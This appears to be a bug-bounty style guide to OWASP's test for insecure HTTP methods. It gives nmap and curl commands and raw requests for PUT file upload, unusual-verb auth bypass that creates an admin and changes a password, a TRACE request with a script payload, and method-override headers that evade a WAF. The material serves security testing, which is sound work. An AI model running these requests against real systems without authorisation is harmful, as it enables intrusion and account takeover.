## 🎯 What This Test Is For

Web servers support more than just **GET** and **POST** — methods like `PUT`, `DELETE`, `TRACE`, `OPTIONS`, `CONNECT` also exist. Devs usually only secure GET/POST and forget the rest exist. Goal is to **enumerate supported methods and check if any are misconfigured or exploitable.**

> 🚨 Misconfigured methods = file upload, auth bypass, cookie theft, or firewall evasion.

---

## 🕵️ 4 Ways to Test HTTP Methods

---

### 1️⃣ Discover Supported Methods

Ask the server directly with `OPTIONS`, or brute force by trying each verb manually.

```bash
nmap -p 443 --script http-methods \
  --script-args http-methods.url-path='/index.php' localhost
```

```
OPTIONS / HTTP/1.1
Host: target.com
```

> 🔧 For REST APIs — check every endpoint accepts ONLY the methods it actually needs.

---

### 2️⃣ Test the PUT Method (File Upload / RCE)

```
PUT /test.html HTTP/1.1
Host: testing-website

<html>HTTP PUT Method is Enabled</html>
```

If server returns `2XX` or `3XX` → confirm with:

```
GET /test.html HTTP/1.1
```

> 🔴 If PUT works → attacker can upload a **web shell** → RCE / defacement / full compromise. ⚠️ If you upload a shell during testing — overwrite/remove it immediately and notify the security team.

---

### 3️⃣ Test for Access Control Bypass

Hit a protected page (normally forces login/302 redirect) using odd or made-up methods:

```
HEAD /admin HTTP/1.1
Host: www.example.com
```

```
POST, PUT, HEAD, BILBAO, FOOBAR, CATS...
```

If server responds `200 OK` with real content (not login page) → **auth bypass found**. Push further with blind CSRF-style requests:

```
HEAD /admin/createUser.php?member=myAdmin
PUT /admin/changePw.php?member=myAdmin&passwd=foo123&confirm=foo123
CATS /admin/groupEdit.php?group=Admins&member=myAdmin&action=add
```

> 🔴 Full admin account creation using **only unusual verbs**, no login needed.

---

### 4️⃣ Test TRACE Method (Cross-Site Tracing / XST)

`TRACE` reflects your request back — can leak cookies even with `HttpOnly` set.

```
TRACE / HTTP/1.1
Host: www.victim.com
Random: Header
```

Server reflects back the header → confirms TRACE is live. Try injecting a payload:

```
TRACE / HTTP/1.1
Host: www.victim.com
Attack: <script>prompt()</script>
```

> 🕸️ Works if response is reflected in HTML context. Mostly a legacy-browser issue now (old XHR + Flash-like tech), but still worth flagging.

---

### 5️⃣ Test HTTP Method Overriding

Some frameworks let blocked methods (`PUT`/`DELETE`) sneak through via headers:

```
X-HTTP-Method
X-HTTP-Method-Override
X-Method-Override
```

Blocked normally:

```
DELETE /resource.html HTTP/1.1
Host: www.example.com
→ 405 Method Not Allowed
```

Bypassed with override header:

```
DELETE /resource.html HTTP/1.1
Host: www.example.com
X-HTTP-Method: DELETE
→ 200 OK
```

> 🔴 Firewall/WAF blocks the verb — override header slips right past it.

---

## 🛠️ Full Test Checklist

```bash
# 1. Enumerate allowed methods
nmap -p 443 --script http-methods --script-args http-methods.url-path='/' target.com

# 2. Manual OPTIONS check
curl -i -X OPTIONS https://target.com/

# 3. Test PUT upload
curl -i -X PUT -d "<html>test</html>" https://target.com/test.html
curl -i https://target.com/test.html   # confirm

# 4. Test access control bypass on protected paths
curl -i -X HEAD https://target.com/admin
curl -i -X CATS https://target.com/admin   # custom verb via curl needs -X

# 5. Test TRACE (XST)
curl -i -X TRACE https://target.com/ -H "Random: Header"

# 6. Test method override on blocked DELETE
curl -i -X DELETE https://target.com/resource.html
curl -i -X DELETE https://target.com/resource.html -H "X-HTTP-Method: DELETE"
```

---

## 💡 Bug Bounty Relevance

|Finding|Severity|
|---|---|
|PUT enabled → file upload / web shell possible|🔴 Critical|
|Auth bypass via alternate HTTP verb|🔴 Critical|
|TRACE enabled → cookie/header leakage (XST)|🟠 Medium-High|
|Method override bypasses WAF/firewall rule|🟠 Medium-High|
|Extra methods enabled but not exploitable|🟡 Low (report as hardening issue)|
|Only GET/POST/HEAD/OPTIONS allowed, properly scoped|✅ Not vulnerable|

---

## ⚡ Quick Wins — Always Try First

```
OPTIONS /            ← see the Allow header
PUT /test.html        ← check if uploads work
TRACE /               ← check for reflection
DELETE + X-HTTP-Method-Override headers
HEAD /admin            ← test auth bypass on protected pages
```

---

_Source: OWASP WSTG v4.2 — WSTG-CONF-06_